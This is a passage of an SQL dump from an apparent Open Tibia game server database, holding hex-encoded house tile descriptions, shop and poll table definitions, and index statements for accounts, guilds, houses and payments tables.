(94, 0, 0x29041a040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(94, 0, 0x22041c040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233934272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203836303030303020676f6c6420636f696e732e00, ''),
(95, 0, 0x1a0417040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(95, 0, 0x150418040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233935272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203139303030303020676f6c6420636f696e732e00, ''),
(95, 0, 0x1a0418040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(96, 0, 0x02042e040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(96, 0, 0x02042f040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(96, 0, 0x06042e040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233936272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203839303030303020676f6c6420636f696e732e00, ''),
(96, 0, 0x0b042c040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233936272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203839303030303020676f6c6420636f696e732e00, ''),
(98, 0, 0x080435040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233938272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203631303030303020676f6c6420636f696e732e00, ''),
(99, 0, 0xf2033b040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233939272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203436303030303020676f6c6420636f696e732e00, ''),
(99, 0, 0xf50338040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(99, 0, 0xf50339040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(99, 0, 0xf70338040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(99, 0, 0xf70339040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(99, 0, 0xf40339040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233939272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203436303030303020676f6c6420636f696e732e00, ''),
(99, 0, 0xf8033a040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233939272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203436303030303020676f6c6420636f696e732e00, ''),
(100, 0, 0xee0344040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(100, 0, 0xee0345040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(100, 0, 0xf00342040601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313030272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203535303030303020676f6c6420636f696e732e00, ''),
(100, 0, 0xf30343040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313030272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203535303030303020676f6c6420636f696e732e00, ''),
(101, 0, 0xfb0342040701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313031272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203536303030303020676f6c6420636f696e732e00, ''),
(102, 0, 0x150437040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(102, 0, 0x100438040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313032272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203137303030303020676f6c6420636f696e732e00, ''),
(102, 0, 0x150438040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(103, 0, 0x14042f040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313033272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203333303030303020676f6c6420636f696e732e00, ''),
(103, 0, 0x100430040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313033272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203333303030303020676f6c6420636f696e732e00, ''),
(103, 0, 0x140431040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(103, 0, 0x140432040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(104, 0, 0x1a042b040701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313034272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203235303030303020676f6c6420636f696e732e00, ''),
(104, 0, 0x1f042b040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(104, 0, 0x1c042d040701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313034272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203235303030303020676f6c6420636f696e732e00, ''),
(104, 0, 0x1f042c040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(105, 0, 0x2e04ed030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(105, 0, 0x2e04ee030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(105, 0, 0x2c04ec030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313035272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203639303030303020676f6c6420636f696e732e00, ''),
(106, 0, 0x3304ef030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313036272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203738303030303020676f6c6420636f696e732e00, ''),
(106, 0, 0x3704ec030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313036272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203738303030303020676f6c6420636f696e732e00, ''),
(106, 0, 0x3704f2030601000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(106, 0, 0x3704f2030701000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(106, 0, 0x3804f2030701000000861e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(107, 0, 0x3e04eb030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(107, 0, 0x3e04ec030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(107, 0, 0x4104e7030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313037272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203238303030303020676f6c6420636f696e732e00, ''),
(107, 0, 0x4004ed030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313037272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203238303030303020676f6c6420636f696e732e00, ''),
(108, 0, 0x4504e7030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313038272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203432303030303020676f6c6420636f696e732e00, ''),
(108, 0, 0x4804eb030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(108, 0, 0x4504ed030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313038272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203432303030303020676f6c6420636f696e732e00, ''),
(108, 0, 0x4804ec030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(109, 0, 0x4d04e8030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313039272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203338303030303020676f6c6420636f696e732e00, ''),
(109, 0, 0x4a04ec030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(109, 0, 0x4a04ed030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(109, 0, 0x5004ec030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(109, 0, 0x5004ed030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(110, 0, 0x4904de030701000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(110, 0, 0x4a04de030701000000861e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(110, 0, 0x4b04e1030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313130272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203139303030303020676f6c6420636f696e732e00, ''),
(111, 0, 0x4904d7030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(111, 0, 0x4404d9030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313131272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203136303030303020676f6c6420636f696e732e00, ''),
(111, 0, 0x4904d8030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(112, 0, 0x3f04dd030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313132272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203733303030303020676f6c6420636f696e732e00, ''),
(112, 0, 0x3f04e3030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313132272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203733303030303020676f6c6420636f696e732e00, ''),
(112, 0, 0x4104db030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(112, 0, 0x4104dc030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(112, 0, 0x4204e0030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(112, 0, 0x4204e1030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(113, 0, 0x2604d8030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(113, 0, 0x2604d9030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(113, 0, 0x2704dc030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313133272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203330303030303020676f6c6420636f696e732e00, ''),
(114, 0, 0x2804df030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313134272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203139303030303020676f6c6420636f696e732e00, ''),
(114, 0, 0x2c04e0030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(114, 0, 0x2c04e1030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(115, 0, 0x2c04e3030701000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(115, 0, 0x2d04e3030701000000861e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(115, 0, 0x2a04e8030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313135272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203238303030303020676f6c6420636f696e732e00, ''),
(116, 0, 0x3204e7030601000000851e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(116, 0, 0x3304e7030601000000861e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(116, 0, 0x3304e8030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313136272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203536303030303020676f6c6420636f696e732e00, ''),
(117, 0, 0x2f04da030601000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(117, 0, 0x2f04db030601000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(117, 0, 0x2f04da030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(117, 0, 0x2f04db030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(117, 0, 0x3304d9030601000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313137272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203834303030303020676f6c6420636f696e732e00, ''),
(117, 0, 0x3304d9030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313137272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203834303030303020676f6c6420636f696e732e00, ''),
(117, 0, 0x3604da030701000000831e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(117, 0, 0x3604db030701000000841e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(117, 0, 0x3704dc030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313137272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203834303030303020676f6c6420636f696e732e00, ''),
(118, 0, 0xf30329040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(118, 0, 0xf3032a040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(118, 0, 0xf6032a040601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313138272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203132303030303020676f6c6420636f696e732e00, ''),
(119, 0, 0xf00322040501000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(119, 0, 0xf00323040501000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(119, 0, 0xf40322040501000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f7573652023313139272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(459, 0, 0xfc0d89020701000000c3048001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203136303030303020676f6c6420636f696e732e00, ''),
(460, 0, 0x010e87020701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(460, 0, 0x020e87020701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(460, 0, 0x080e84020701000000271900, ''),
(460, 0, 0x010e89020701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(460, 0, 0x020e89020701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(460, 0, 0x040e89020701000000c3048001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203239303030303020676f6c6420636f696e732e00, ''),
(461, 0, 0xf80d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(461, 0, 0xf80d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(461, 0, 0xfa0d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(461, 0, 0xfa0d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(461, 0, 0xf80d91020701000000bc048001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(461, 0, 0xf90d90020701000000b9048001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(461, 0, 0xfc0d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(461, 0, 0xfc0d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(461, 0, 0xfb0d9402070100000026198001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(462, 0, 0xee0d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(462, 0, 0xee0d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(462, 0, 0xee0d91020701000000bc048001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(462, 0, 0xef0d90020701000000b9048001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(462, 0, 0xf00d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(462, 0, 0xf00d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(462, 0, 0xf20d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(462, 0, 0xf20d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(462, 0, 0xf10d9402070100000026198001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(463, 0, 0xe70d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(463, 0, 0xe70d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(463, 0, 0xe70d91020701000000bc048001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, ''),
(463, 0, 0xe90d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(463, 0, 0xe90d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, '');
INSERT INTO `tile_store` (`house_id`, `world_id`, `data`, `serial`) VALUES
(463, 0, 0xeb0d90020601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(463, 0, 0xeb0d91020601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(463, 0, 0xe80d90020701000000b9048001000b006465736372697074696f6e014c00000049742062656c6f6e677320746f20686f7573652027272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203339303030303020676f6c6420636f696e732e00, '');

-- --------------------------------------------------------

--
-- Table structure for table `z_ots_comunication`
--

CREATE TABLE `z_ots_comunication` (
  `id` int(11) NOT NULL,
  `name` varchar(255) NOT NULL DEFAULT '',
  `type` varchar(255) NOT NULL DEFAULT '',
  `action` varchar(255) NOT NULL DEFAULT '',
  `param1` varchar(255) NOT NULL DEFAULT '',
  `param2` varchar(255) NOT NULL DEFAULT '',
  `param3` varchar(255) NOT NULL DEFAULT '',
  `param4` varchar(255) NOT NULL DEFAULT '',
  `param5` varchar(255) NOT NULL DEFAULT '',
  `param6` varchar(255) NOT NULL DEFAULT '',
  `param7` varchar(255) NOT NULL DEFAULT '',
  `delete_it` int(11) NOT NULL DEFAULT 1
) ENGINE=MyISAM DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `z_polls`
--

CREATE TABLE `z_polls` (
  `id` int(11) NOT NULL,
  `question` varchar(255) NOT NULL,
  `description` varchar(255) NOT NULL,
  `end` int(11) NOT NULL DEFAULT 0,
  `start` int(11) NOT NULL DEFAULT 0,
  `answers` int(11) NOT NULL DEFAULT 0,
  `votes_all` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `z_polls_answers`
--

CREATE TABLE `z_polls_answers` (
  `poll_id` int(11) NOT NULL,
  `answer_id` int(11) NOT NULL,
  `answer` varchar(255) NOT NULL,
  `votes` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `z_shop_categories`
--

CREATE TABLE `z_shop_categories` (
  `id` int(11) NOT NULL,
  `name` varchar(32) NOT NULL,
  `description` varchar(255) NOT NULL DEFAULT '',
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=MyISAM DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `z_shop_categories`
--

INSERT INTO `z_shop_categories` (`id`, `name`, `description`, `hidden`) VALUES
(1, 'item', 'Equipments', 0),
(2, 'outfit', 'Outfits', 0),
(3, 'mounts', 'Mounts', 0),
(4, 'misc', 'Others', 0),
(5, 'prem', 'Premium Account', 0);

-- --------------------------------------------------------

--
-- Table structure for table `z_shop_history`
--

CREATE TABLE `z_shop_history` (
  `id` int(11) NOT NULL,
  `comunication_id` int(11) NOT NULL DEFAULT 0,
  `to_name` varchar(255) NOT NULL DEFAULT '0',
  `to_account` int(11) NOT NULL DEFAULT 0,
  `from_nick` varchar(255) NOT NULL DEFAULT '',
  `from_account` int(11) NOT NULL DEFAULT 0,
  `price` int(11) NOT NULL DEFAULT 0,
  `offer_id` int(11) NOT NULL DEFAULT 0,
  `trans_state` varchar(255) NOT NULL,
  `trans_start` int(11) NOT NULL DEFAULT 0,
  `trans_real` int(11) NOT NULL DEFAULT 0,
  `is_pacc` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=MyISAM DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `z_shop_offer`
--

CREATE TABLE `z_shop_offer` (
  `id` int(11) NOT NULL,
  `points` int(11) NOT NULL DEFAULT 0,
  `itemid1` int(11) NOT NULL DEFAULT 0,
  `count1` int(11) NOT NULL DEFAULT 0,
  `itemid2` int(11) NOT NULL DEFAULT 0,
  `count2` int(11) NOT NULL DEFAULT 0,
  `offer_type` varchar(255) DEFAULT NULL,
  `offer_description` text NOT NULL,
  `offer_name` varchar(255) NOT NULL DEFAULT '',
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=MyISAM DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Indexes for dumped tables
--

--
-- Indexes for table `accounts`
--
ALTER TABLE `accounts`
  ADD PRIMARY KEY (`id`),
  ADD UNIQUE KEY `name` (`name`);

--
-- Indexes for table `account_viplist`
--
ALTER TABLE `account_viplist`
  ADD UNIQUE KEY `account_id_2` (`account_id`,`player_id`),
  ADD KEY `account_id` (`account_id`),
  ADD KEY `player_id` (`player_id`),
  ADD KEY `world_id` (`world_id`);

--
-- Indexes for table `auction_system`
--
ALTER TABLE `auction_system`
  ADD PRIMARY KEY (`id`);

--
-- Indexes for table `auction_system_g`
--
ALTER TABLE `auction_system_g`
  ADD PRIMARY KEY (`id`);

--
-- Indexes for table `bans`
--
ALTER TABLE `bans`
  ADD PRIMARY KEY (`id`),
  ADD KEY `type` (`type`,`value`),
  ADD KEY `active` (`active`);

--
-- Indexes for table `cams`
--
ALTER TABLE `cams`
  ADD UNIQUE KEY `hash` (`hash`),
  ADD KEY `account_id` (`account_id`),
  ADD KEY `player_id` (`player_id`);

--
-- Indexes for table `characters_market`
--
ALTER TABLE `characters_market`
  ADD PRIMARY KEY (`id`);

--
-- Indexes for table `crypto_payments`
--
ALTER TABLE `crypto_payments`
  ADD PRIMARY KEY (`paymentID`),
  ADD UNIQUE KEY `key3` (`boxID`,`orderID`,`userID`,`txID`,`amount`,`addr`),
  ADD KEY `boxID` (`boxID`),
  ADD KEY `boxType` (`boxType`),
  ADD KEY `userID` (`userID`),
  ADD KEY `countryID` (`countryID`),
  ADD KEY `orderID` (`orderID`),
  ADD KEY `amount` (`amount`),
  ADD KEY `amountUSD` (`amountUSD`),
  ADD KEY `coinLabel` (`coinLabel`),
  ADD KEY `unrecognised` (`unrecognised`),
  ADD KEY `addr` (`addr`),
  ADD KEY `txID` (`txID`),
  ADD KEY `txDate` (`txDate`),
  ADD KEY `txConfirmed` (`txConfirmed`),
  ADD KEY `txCheckDate` (`txCheckDate`),
  ADD KEY `processed` (`processed`),
  ADD KEY `processedDate` (`processedDate`),
  ADD KEY `recordCreated` (`recordCreated`),
  ADD KEY `key1` (`boxID`,`orderID`),
  ADD KEY `key2` (`boxID`,`orderID`,`userID`);

--
-- Indexes for table `donations`
--
ALTER TABLE `donations`
  ADD PRIMARY KEY (`id`);

--
-- Indexes for table `donation_rewards`
--
ALTER TABLE `donation_rewards`
  ADD PRIMARY KEY (`amount`);

--
-- Indexes for table `environment_killers`
--
ALTER TABLE `environment_killers`
  ADD KEY `kill_id` (`kill_id`);

--
-- Indexes for table `global_storage`
--
ALTER TABLE `global_storage`
  ADD UNIQUE KEY `key` (`key`,`world_id`);

--
-- Indexes for table `guilds`
--
ALTER TABLE `guilds`
  ADD PRIMARY KEY (`id`),
  ADD UNIQUE KEY `name` (`name`,`world_id`);

--
-- Indexes for table `guild_invites`
--
ALTER TABLE `guild_invites`
  ADD UNIQUE KEY `player_id` (`player_id`,`guild_id`),
  ADD KEY `guild_id` (`guild_id`);

--
-- Indexes for table `guild_kills`
--
ALTER TABLE `guild_kills`
  ADD PRIMARY KEY (`id`),
  ADD KEY `guild_id` (`guild_id`),
  ADD KEY `war_id` (`war_id`),
  ADD KEY `death_id` (`death_id`);

--
-- Indexes for table `guild_ranks`
--
ALTER TABLE `guild_ranks`
  ADD PRIMARY KEY (`id`),
  ADD KEY `guild_id` (`guild_id`);

--
-- Indexes for table `guild_wars`
--
ALTER TABLE `guild_wars`
  ADD PRIMARY KEY (`id`),
  ADD KEY `status` (`status`),
  ADD KEY `guild_id` (`guild_id`),
  ADD KEY `enemy_id` (`enemy_id`);

--
-- Indexes for table `houses`
--
ALTER TABLE `houses`
  ADD UNIQUE KEY `id` (`id`,`world_id`);

--
-- Indexes for table `house_auctions`
--
ALTER TABLE `house_auctions`
  ADD UNIQUE KEY `house_id` (`house_id`,`world_id`),
  ADD KEY `player_id` (`player_id`);

--
-- Indexes for table `house_data`
--
ALTER TABLE `house_data`
  ADD UNIQUE KEY `house_id` (`house_id`,`world_id`);

--
-- Indexes for table `house_lists`
--
ALTER TABLE `house_lists`
  ADD UNIQUE KEY `house_id` (`house_id`,`world_id`,`listid`);

--
-- Indexes for table `killers`
--
ALTER TABLE `killers`
  ADD PRIMARY KEY (`id`),
  ADD KEY `death_id` (`death_id`);

--
-- Indexes for table `list_of_items`
--
ALTER TABLE `list_of_items`
  ADD PRIMARY KEY (`id`);

--
-- Indexes for table `live_casts`
--
ALTER TABLE `live_casts`
  ADD UNIQUE KEY `player_id_2` (`player_id`);

--
